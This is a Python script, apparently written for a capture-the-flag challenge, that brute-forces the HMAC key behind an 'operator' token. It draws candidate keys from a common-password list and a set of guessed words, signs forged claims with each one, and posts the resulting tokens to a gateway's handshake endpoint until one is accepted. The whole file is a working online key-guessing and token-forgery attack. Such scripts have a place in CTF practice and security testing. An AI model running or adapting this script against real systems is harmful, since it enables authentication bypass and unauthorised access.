#!/usr/bin/env python3
"""Online operator-key test with additional message variants:
   C: padded urlsafe base64 of payload
   D: json.dumps(claims) with default spaces
Same candidate keys as opkey_test.py.
"""
import sys, json, time, base64, hmac, hashlib
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw
from cryptography.hazmat.primitives.asymmetric import ec
from cryptography.hazmat.primitives import serialization

NCSC = '/home/thinh/.local/share/seclists/Passwords/Common-Credentials/100k-most-used-passwords-NCSC.txt'

def candidates():
    seen=set(); out=[]
    def add(s):
        if isinstance(s,bytes): s=s.decode('latin1')
        if s and s not in seen: seen.add(s); out.append(s)
    try:
        for i,line in enumerate(open(NCSC,'rb')):
            if i>=120: break
            w=line.rstrip(b'\r\n')
            if w: add(w)
    except Exception: pass
    for w in ["operator","operator1","operator123","operator42","operator42!","Operator123!","operator2026",
              "mykey42","opkey","opkey42","op-key","operator-key","operator_key","operatorkey",
              "operator-access","operator_access","operatoraccess","operator-secret","operator_secret",
              "blackbox","blackbox1","blackbox123","blackbox42","blackbox-operator","blackbox_operator",
              "northwind","northwind1","northwind123","telemetry","gateway","gw","access","accesskey",
              "access_key","access-key","secretkey","secret_key","supersecret","changeme","admin","admin123",
              "root","toor","op","ops","ops42","op42","operator1234","op123","operator!","Operator1",
              "operatorpass","operator-pass","operator_pass","oppass","op_pass","blackbox-gw",
              "blackbox-gw-1.4.2","blackbox:gw:v1","blackbox:gw:v2","gw/v2","j6fz%Q9S2YJC?x|u",
              "northwind-telemetry","northwind_telemetry","telemetry-operator","telemetry_operator",
              "incident","review","incident-review","incident_review","readonly","read-only","read_only",
              "legacy","archive","ga","oncall","noc","audit","sre","netops","secops","platform"]:
        add(w)
    return out

def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b'=').decode()

def main():
    keys=candidates()[:90]
    priv=ec.generate_private_key(ec.SECP256R1())
    cpub=base64.b64encode(priv.public_key().public_bytes(serialization.Encoding.X962, serialization.PublicFormat.UncompressedPoint)).decode()
    now=int(time.time())
    claims={"typ":"operator","sub":"operator","iat":now}
    payload=json.dumps(claims,separators=(",",":")).encode()
    pl=b64u(payload)
    plpad=base64.urlsafe_b64encode(payload).decode()
    sp=json.dumps(claims).encode()
    for i,k in enumerate(keys):
        kb=k.encode('latin1','ignore')
        for vn,msg in (("b64pad",plpad.encode()),("spaces",sp)):
            sig=hmac.new(kb,msg,hashlib.sha256).digest()
            tok=pl+"."+b64u(sig)
            try:
                st,hd,body=gw.http_post_json('/api/transport/handshake',{"guest_token":tok,"client_pub":cpub})
            except Exception as e:
                print("EXC",k,vn,e,flush=True); time.sleep(5); continue
            if st==200:
                print("HIT!!",repr(k),vn,body[:200],flush=True); return
            time.sleep(0.7)
        if (i+1)%10==0: print(f"progress {i+1}/{len(keys)}",flush=True)
    print("no hit",flush=True)

if __name__=='__main__': main()
